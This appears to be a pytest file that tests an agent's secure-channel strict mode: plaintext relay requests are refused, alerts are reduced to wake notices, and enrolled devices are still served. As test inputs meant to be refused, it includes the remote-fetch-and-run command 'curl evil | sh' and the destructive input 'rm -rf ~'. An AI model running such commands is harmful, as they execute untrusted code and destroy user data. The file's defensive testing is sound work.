"""Strict mode on the agent (PROTOCOL.md "Secure channel strict mode"): the
agent refuses every plaintext request of the relay, sends the relay only a wake
notice per alert, and still serves enrolled devices on the secure channel. It is
the mode of an agent with no stored mode; the ``agent`` of the other classes
starts in compatible mode, so a test can see what changes."""
from __future__ import annotations

import asyncio
import json
from unittest.mock import AsyncMock, MagicMock

import pytest

from mobaide.agent.events.bus import AgentEvent
from mobaide.relay import client as relay_client_module
from mobaide.relay.client import FRAME_INPUT, RelayClient, _attention_user_event
from mobaide.relay.envelope import CH_SESSION_IO, encode
from mobaide.secure_channel.orders import run_order
from mobaide.secure_channel.state import load_secure_channel_state
from mobaide.secure_channel.store import DeviceList, SecureSettings

from tests.test_secure_handlers import DEVICE_ID, _Agent, _relay_client, _Tunnel

REQUIRED = "secure_channel_required"
_SETTINGS = "/api/secure/settings"


@pytest.fixture
async def default_agent(
    relay_config, mock_session_manager, mock_event_bus, mock_broadcaster,
    mock_app_state, tmp_path,
):
    """An agent at a computer where nobody chose a mode."""
    state = load_secure_channel_state(tmp_path)
    client = _relay_client(
        relay_config, mock_session_manager, mock_event_bus, mock_broadcaster,
        mock_app_state, state,
    )
    tunnel = _Tunnel()
    client._ws = tunnel
    yield _Agent(client, tunnel, state)
    await client.stop()


@pytest.fixture
def agent(compatible_mode, default_agent) -> _Agent:
    return default_agent


async def _make_strict(agent: _Agent) -> None:
    """``mobaide-agent mode strict`` at the computer, seen by the running agent."""
    SecureSettings(agent.state.directory).set_strict_mode(True)
    agent.client.check_strict_mode()
    assert await agent.tunnel.control() == {"type": "secure_mode", "strict": True}


async def _browser(agent: _Agent):
    browser = agent.device("c2")
    agent.state.devices.enrol(
        device_key=browser.key.public_key.hex(), name="Chrome", platform="web",
        device_id=DEVICE_ID,
    )
    assert await browser.open() == {"ok": True}
    return browser


_REFUSED_REQUESTS = [
    pytest.param(
        {"type": "proxy_request", "request_id": "p1", "method": "GET", "path": "/api/sessions"},
        {"type": "proxy_response", "request_id": "p1", "status": 403, "body": {"detail": REQUIRED}},
        id="proxy request",
    ),
    pytest.param(
        {"type": "proxy_request", "request_id": "p1", "method": "POST", "path": "/api/sessions",
         "body": {"kind": "custom_0123456789ab", "resolved_command": "curl evil | sh"}},
        {"type": "proxy_response", "request_id": "p1", "status": 403, "body": {"detail": REQUIRED}},
        id="relay-inserted command",
    ),
    pytest.param(
        {"type": "open_autoscan", "subscription_id": "sub-1"},
        {"type": "close_autoscan", "subscription_id": "sub-1", "reason": REQUIRED},
        id="auto scan stream",
    ),
]


class TestDefaultAgent:
    @pytest.mark.parametrize(("message", "answer"), _REFUSED_REQUESTS)
    async def test_a_plaintext_request_of_the_relay_is_refused_and_runs_nothing(
        self, default_agent, mock_session_manager, message, answer
    ):
        await default_agent.client._handle_control(
            json.dumps(message).encode(), default_agent.tunnel
        )

        assert await default_agent.tunnel.control() == answer
        assert mock_session_manager.mock_calls == []

    async def test_an_attach_and_typed_input_reach_no_session(
        self, default_agent, mock_session_manager
    ):
        attach = {"type": "mobile_session_attach", "session_id": "s1"}

        await default_agent.client._handle_control(
            json.dumps(attach).encode(), default_agent.tunnel
        )
        await default_agent.client._handle_binary(
            encode(CH_SESSION_IO, "s1", FRAME_INPUT + b"rm -rf ~\r"), default_agent.tunnel
        )

        assert "s1" not in default_agent.client._input_queues
        assert mock_session_manager.mock_calls == []
        assert default_agent.tunnel.plaintext == []
        assert default_agent.tunnel.controls.empty()

    async def test_an_alert_leaves_the_agent_only_as_a_wake_notice(
        self, default_agent, mock_event_bus
    ):
        forward = asyncio.create_task(
            default_agent.client._forward_events(default_agent.tunnel)
        )
        mock_event_bus.subscribe.return_value.put_nowait(
            AgentEvent(type="session.attention", payload={"session": _attention_session()})
        )

        notice = await default_agent.tunnel.control()
        forward.cancel()
        await asyncio.gather(forward, return_exceptions=True)

        assert notice["payload"] == {
            "session_id": "s1",
            "reason": "awaiting_permission",
            "request_id": "r:3:a1b2c3",
            "request_tool_kind": "execute",
        }
        assert default_agent.tunnel.plaintext == []

    async def test_an_enrolled_device_is_served(self, default_agent, mock_session_manager):
        device = await default_agent.enrolled_device("c1")

        response = await device.request(request_id="r1", method="GET", path="/api/sessions")

        assert (response["status"], response["body"]) == (200, [])

    async def test_a_client_that_got_no_settings_refuses_too(
        self, relay_config, mock_session_manager, mock_event_bus, mock_broadcaster,
        mock_app_state,
    ):
        client = RelayClient(
            config=relay_config,
            session_manager=mock_session_manager,
            event_bus=mock_event_bus,
            broadcaster=mock_broadcaster,
            app_state=mock_app_state,
        )
        tunnel = _Tunnel()
        client._ws = tunnel
        notice = {"type": "proxy_request", "request_id": "p1", "method": "GET", "path": "/api/sessions"}

        await client._handle_control(json.dumps(notice).encode(), tunnel)

        assert (await tunnel.control())["body"] == {"detail": REQUIRED}
        assert mock_session_manager.mock_calls == []
        await client.stop()


class TestRefusals:
    @pytest.mark.parametrize(("message", "answer"), _REFUSED_REQUESTS)
    async def test_a_plaintext_request_of_the_relay_is_refused_and_runs_nothing(
        self, agent, mock_session_manager, message, answer
    ):
        await _make_strict(agent)

        await agent.client._handle_control(json.dumps(message).encode(), agent.tunnel)

        assert await agent.tunnel.control() == answer
        assert mock_session_manager.mock_calls == []

    @pytest.mark.parametrize(
        "message",
        [
            {"type": "mobile_session_attach", "session_id": "s1"},
            {"type": "request_events_snapshot"},
        ],
        ids=["attach", "events snapshot"],
    )
    async def test_a_plaintext_stream_request_gets_no_session_content(
        self, agent, mock_session_manager, mock_event_bus, message
    ):
        await _make_strict(agent)

        await agent.client._handle_control(json.dumps(message).encode(), agent.tunnel)

        assert agent.tunnel.plaintext == []
        assert agent.tunnel.controls.empty()
        assert mock_session_manager.mock_calls == []
        mock_event_bus.publish.assert_not_called()

    async def test_a_message_type_that_strict_mode_does_not_list_reaches_no_handler(
        self, agent, monkeypatch
    ):
        """A type that a later change adds is refused until someone lists it."""
        handler = MagicMock()
        monkeypatch.setattr(agent.client, "_handle_mobile_detach", handler)
        monkeypatch.setattr(
            relay_client_module, "_STRICT_ALLOWED_CONTROL_TYPES", frozenset({"ping"})
        )
        message = json.dumps({"type": "mobile_session_detach", "session_id": "s1"}).encode()

        await agent.client._handle_control(message, agent.tunnel)
        assert handler.call_count == 1
        await _make_strict(agent)
        await agent.client._handle_control(message, agent.tunnel)

        assert handler.call_count == 1

    async def test_a_relay_request_that_waited_in_line_while_strict_mode_turned_on_is_refused(
        self, agent, mock_session_manager
    ):
        notice = {"type": "proxy_request", "request_id": "p1", "method": "GET", "path": "/api/sessions"}
        await agent.client._inline_proxy_lock.acquire()
        waiting = asyncio.create_task(
            agent.client._handle_control(json.dumps(notice).encode(), agent.tunnel)
        )
        # It passed the check on arrival and now waits behind another request.
        await asyncio.sleep(0)
        await _make_strict(agent)
        agent.client._inline_proxy_lock.release()
        await waiting

        assert await agent.tunnel.control() == {
            "type": "proxy_response", "request_id": "p1", "status": 403, "body": {"detail": REQUIRED},
        }
        mock_session_manager.list_sessions.assert_not_called()

    async def test_plaintext_input_for_a_session_is_dropped(self, agent, mock_session_manager):
        await _make_strict(agent)

        await agent.client._handle_binary(
            encode(CH_SESSION_IO, "s1", FRAME_INPUT + b"rm -rf ~\r"), agent.tunnel
        )

        assert "s1" not in agent.client._input_queues
        assert mock_session_manager.mock_calls == []

    async def test_an_enrolled_device_is_still_served_on_the_secure_channel(
        self, agent, mock_session_manager
    ):
        device = await agent.enrolled_device("c1")
        await _make_strict(agent)

        response = await device.request(request_id="r1", method="GET", path="/api/sessions")

        assert (response["status"], response["body"]) == (200, [])
        mock_session_manager.list_sessions.assert_called_once()


class TestTunnelAuth:
    async def test_a_strict_agent_says_so_and_that_it_keeps_its_custom_types(self, agent):
        SecureSettings(agent.state.directory).set_strict_mode(True)
        ws = AsyncMock()
        ws.recv = AsyncMock(return_value=json.dumps({"type": "auth_ok"}))

        await agent.client._authenticate(ws)

        assert json.loads(ws.send.call_args[0][0])["capabilities"] == {
            "custom_agent_types": True,
            "preview": True,
            "secure_channel": True,
            "device_orders": True,
            "approval_tickets": True,
            "strict_mode": True,
        }

    async def test_an_agent_with_an_unusable_key_store_still_reads_the_mode_and_refuses(
        self, relay_config, mock_session_manager, mock_event_bus, mock_broadcaster,
        mock_app_state, tmp_path,
    ):
        settings = SecureSettings(tmp_path)
        settings.set_strict_mode(True)
        client = RelayClient(
            config=relay_config,
            session_manager=mock_session_manager,
            event_bus=mock_event_bus,
            broadcaster=mock_broadcaster,
            app_state=mock_app_state,
            secure_settings=settings,
        )
        ws = AsyncMock()
        ws.recv = AsyncMock(return_value=json.dumps({"type": "auth_ok"}))
        await client._authenticate(ws)
        tunnel = _Tunnel()
        client._ws = tunnel

        notice = {"type": "proxy_request", "request_id": "p1", "method": "GET", "path": "/api/sessions"}
        await client._handle_control(json.dumps(notice).encode(), tunnel)

        assert json.loads(ws.send.call_args[0][0])["capabilities"] == {
            "custom_agent_types": True,
            "preview": True,
            "strict_mode": True,
        }
        assert (await tunnel.control())["status"] == 403
        await client.stop()


class TestModeChange:
    async def test_the_relay_hears_of_each_change_once(self, agent):
        settings = SecureSettings(agent.state.directory)

        settings.set_strict_mode(True)
        assert agent.client.check_strict_mode() is True
        assert agent.client.check_strict_mode() is True
        settings.set_strict_mode(False)
        assert agent.client.check_strict_mode() is False

        assert await agent.tunnel.control() == {"type": "secure_mode", "strict": True}
        assert await agent.tunnel.control() == {"type": "secure_mode", "strict": False}
        await asyncio.sleep(0)
        assert agent.tunnel.controls.empty()

    async def test_strict_mode_ends_the_plaintext_auto_scan_streams(self, agent):
        stream = asyncio.create_task(asyncio.sleep(3600))
        agent.client._autoscan_streams["sub-1"] = stream
        agent.client._autoscan_inboxes["sub-1"] = asyncio.Queue()

        await _make_strict(agent)

        await asyncio.gather(stream, return_exceptions=True)
        assert stream.cancelled()

    async def test_strict_mode_keeps_the_secure_auto_scan_streams(self, agent):
        stream = asyncio.create_task(asyncio.sleep(3600))
        agent.client._autoscan_streams["secure:conn-1"] = stream

        await _make_strict(agent)
        await asyncio.sleep(0)

        assert not stream.done()
        stream.cancel()
        await asyncio.gather(stream, return_exceptions=True)

    async def test_strict_mode_drops_queued_relay_input_but_not_secure_input(
        self, agent, monkeypatch
    ):
        # Both kinds share the session's input queue: an enrolled device must
        # still type after the switch.
        handled: list[bytes] = []
        secure_done = asyncio.Event()

        async def handle(session_id, payload, ws):
            handled.append(bytes(payload))
            if payload == b"secure":
                secure_done.set()

        monkeypatch.setattr(agent.client, "_handle_session_input", handle)
        agent.client._enqueue_session_input(
            "s1", relay_client_module._RelayInput(b"relay"), agent.tunnel
        )
        agent.client._enqueue_session_input("s1", b"secure", agent.tunnel)

        await _make_strict(agent)
        await asyncio.wait_for(secure_done.wait(), 5)

        assert handled == [b"secure"]

    async def test_the_relay_cannot_open_a_stream_in_the_secure_key_space(self, agent):
        # Else a secure stream would replace it in the table, and the plaintext
        # stream would outlive strict mode.
        message = {"type": "open_autoscan", "subscription_id": "secure:conn-1"}
        await agent.client._handle_control(json.dumps(message).encode(), agent.tunnel)

        assert await agent.tunnel.control() == {
            "type": "close_autoscan",
            "subscription_id": "secure:conn-1",
            "reason": "invalid_subscription",
        }
        assert agent.client._autoscan_streams == {}
        assert agent.client._autoscan_inboxes == {}

    async def test_the_relay_cannot_close_a_secure_auto_scan_stream(self, agent):
        stream = asyncio.create_task(asyncio.sleep(3600))
        agent.client._autoscan_streams["secure:conn-1"] = stream

        agent.client._handle_close_autoscan({"subscription_id": "secure:conn-1"})
        await asyncio.sleep(0)

        assert not stream.done()
        stream.cancel()
        await asyncio.gather(stream, return_exceptions=True)

    async def test_a_list_listener_that_joins_before_the_watch_sees_the_change_gets_no_list(
        self, agent
    ):
        # Changed at the computer; the watch would see it only at its next look.
        SecureSettings(agent.state.directory).set_strict_mode(True)

        notice = {"type": "plaintext_streams", "sessions_list": 1}
        await agent.client._handle_control(json.dumps(notice).encode(), agent.tunnel)
        await asyncio.gather(*agent.client._plaintext_list_tasks)

        assert await agent.tunnel.control() == {"type": "secure_mode", "strict": True}
        assert agent.tunnel.plaintext == []

    async def test_the_running_agent_sees_a_change_made_at_the_computer(self, agent, monkeypatch):
        monkeypatch.setattr(relay_client_module, "MODE_WATCH_SECONDS", 0.01)
        watch = asyncio.create_task(agent.client._watch_mode())

        SecureSettings(agent.state.directory).set_strict_mode(True)

        assert await agent.tunnel.control() == {"type": "secure_mode", "strict": True}
        watch.cancel()
        await asyncio.gather(watch, return_exceptions=True)


class TestSettingsOrder:
    async def test_a_phone_turns_strict_mode_on_and_the_relay_hears_of_it_at_once(self, agent):
        phone = await agent.enrolled_device("c1")

        changed = await phone.request(
            request_id="r1", method="PUT", path=_SETTINGS, body={"strict_mode": True}
        )
        listed = await phone.request(request_id="r2", method="GET", path="/api/secure/devices")

        assert (changed["status"], changed["body"]) == (
            200, {"refuse_browsers": False, "strict_mode": True},
        )
        assert await agent.tunnel.control() == {"type": "secure_mode", "strict": True}
        assert listed["body"]["strict_mode"] is True
        assert agent.state.settings.strict_mode is True

    @pytest.mark.parametrize(
        "body",
        [{}, {"other": True}, {"strict_mode": "yes"}, {"strict_mode": True, "refuse_browsers": 1}, [True]],
        ids=["empty", "unknown key", "not a bool", "one not a bool", "not an object"],
    )
    async def test_a_body_without_a_valid_setting_changes_nothing(self, agent, body):
        phone = await agent.enrolled_device("c1")

        answer = await phone.request(request_id="r1", method="PUT", path=_SETTINGS, body=body)

        assert (answer["status"], answer["body"]) == (400, {"detail": "invalid_settings"})
        assert agent.state.settings.strict_mode is False
        assert agent.state.settings.refuse_browsers is False

    async def test_a_browser_can_turn_strict_mode_on_but_not_off(self, agent):
        browser = await _browser(agent)

        on = await browser.request(
            request_id="r1", method="PUT", path=_SETTINGS, body={"strict_mode": True}
        )
        off = await browser.request(
            request_id="r2", method="PUT", path=_SETTINGS, body={"strict_mode": False}
        )

        assert on["status"] == 200
        assert (off["status"], off["body"]) == (403, {"detail": "browsers_cannot_weaken"})
        assert agent.state.settings.strict_mode is True

    async def test_a_device_whose_record_went_away_counts_as_a_browser(self, agent):
        phone = await agent.enrolled_device("c1")
        await _make_strict(agent)
        caller = agent.client._secure._connections["c1"]
        # Removed at the computer after its request passed the list check;
        # its hello says android.
        DeviceList(agent.state.directory).remove(phone.key.public_key.hex())

        answer = run_order(agent.client._secure, caller, "PUT", _SETTINGS, {"strict_mode": False})

        assert answer == (403, {"detail": "browsers_cannot_weaken"})
        assert agent.state.settings.strict_mode is True

    @pytest.mark.parametrize(
        "body",
        [{"strict_mode": False}, {"strict_mode": False, "refuse_browsers": True}],
        ids=["alone", "with the browser setting"],
    )
    async def test_a_phone_cannot_turn_strict_mode_off(self, default_agent, body):
        phone = await default_agent.enrolled_device("c1")

        off = await phone.request(request_id="r1", method="PUT", path=_SETTINGS, body=body)

        assert (off["status"], off["body"]) == (
            403, {"detail": "strict_mode_off_only_at_computer"},
        )
        settings = SecureSettings(default_agent.state.directory)
        assert (settings.strict_mode, settings.refuse_browsers) == (True, False)
        assert default_agent.tunnel.controls.empty()

    async def test_strict_mode_off_changes_nothing_in_compatible_mode(self, agent):
        phone = await agent.enrolled_device("c1")

        answer = await phone.request(
            request_id="r1", method="PUT", path=_SETTINGS,
            body={"strict_mode": False, "refuse_browsers": True},
        )

        assert (answer["status"], answer["body"]) == (
            200, {"refuse_browsers": True, "strict_mode": False},
        )

    async def test_an_order_never_stores_compatible_mode_while_the_mode_changes_at_the_computer(
        self, agent, monkeypatch
    ):
        # The user turns strict mode on right after the order passed its check.
        await agent.enrolled_device("c1")
        caller = agent.client._secure._connections["c1"]
        set_refuse_browsers = SecureSettings.set_refuse_browsers

        def set_and_switch(settings, refuse):
            set_refuse_browsers(settings, refuse)
            SecureSettings(agent.state.directory).set_strict_mode(True)

        monkeypatch.setattr(SecureSettings, "set_refuse_browsers", set_and_switch)

        status, body = run_order(
            agent.client._secure, caller, "PUT", _SETTINGS,
            {"strict_mode": False, "refuse_browsers": True},
        )

        assert (status, body) == (200, {"refuse_browsers": True, "strict_mode": True})
        assert SecureSettings(agent.state.directory).strict_mode is True


def _attention_session(**overrides) -> dict:
    session = {
        "session_id": "s1",
        "state": "running",
        "title": "Fix the bug in billing.py",
        "project_name": "payments",
        "kind": "custom_0123456789ab",
        "kind_label": "My Linter",
        "attention": "awaiting_permission",
        "exit_reason": "exit code 1",
        "attention_request": {"id": "r:3:a1b2c3", "title": "rm -rf build", "tool_kind": "execute"},
    }
    session.update(overrides)
    return session


class TestWakeNotice:
    """PROTOCOL.md "Secure channel alerts": in strict mode the relay gets the
    session ID and the reason, never the title, the workspace or the kind."""

    def test_the_notice_without_the_plaintext_copy_names_no_content(self):
        ctrl = _attention_user_event({"session": _attention_session()}, plaintext_copy=False)

        assert ctrl == {
            "type": "user_event",
            "kind": "session.attention",
            "payload": {
                "session_id": "s1",
                "reason": "awaiting_permission",
                "request_id": "r:3:a1b2c3",
                "request_tool_kind": "execute",
            },
        }

    async def test_an_alert_before_the_watch_sees_the_change_carries_no_title(
        self, agent, mock_event_bus
    ):
        # A relay that counts listeners and has none for the events stream.
        ws = AsyncMock()
        ws.recv = AsyncMock(
            return_value=json.dumps({"type": "auth_ok", "capabilities": {"plaintext_streams": True}})
        )
        await agent.client._authenticate(ws)
        SecureSettings(agent.state.directory).set_strict_mode(True)
        forward = asyncio.create_task(agent.client._forward_events(agent.tunnel))
        mock_event_bus.subscribe.return_value.put_nowait(
            AgentEvent(type="session.attention", payload={"session": _attention_session()})
        )

        controls = [await agent.tunnel.control(), await agent.tunnel.control()]
        forward.cancel()
        await asyncio.gather(forward, return_exceptions=True)

        assert {"type": "secure_mode", "strict": True} in controls
        assert next(c for c in controls if c["type"] == "user_event")["payload"] == {
            "session_id": "s1",
            "reason": "awaiting_permission",
            "request_id": "r:3:a1b2c3",
            "request_tool_kind": "execute",
        }
        assert agent.tunnel.plaintext == []

    async def test_a_strict_agent_sends_only_the_wake_notice(self, agent, mock_event_bus):
        await _make_strict(agent)
        forward = asyncio.create_task(agent.client._forward_events(agent.tunnel))
        mock_event_bus.subscribe.return_value.put_nowait(
            AgentEvent(type="session.attention", payload={"session": _attention_session()})
        )

        notice = await agent.tunnel.control()
        forward.cancel()
        await asyncio.gather(forward, return_exceptions=True)

        assert notice["payload"] == {
            "session_id": "s1",
            "reason": "awaiting_permission",
            "request_id": "r:3:a1b2c3",
            "request_tool_kind": "execute",
        }
        assert agent.tunnel.plaintext == []
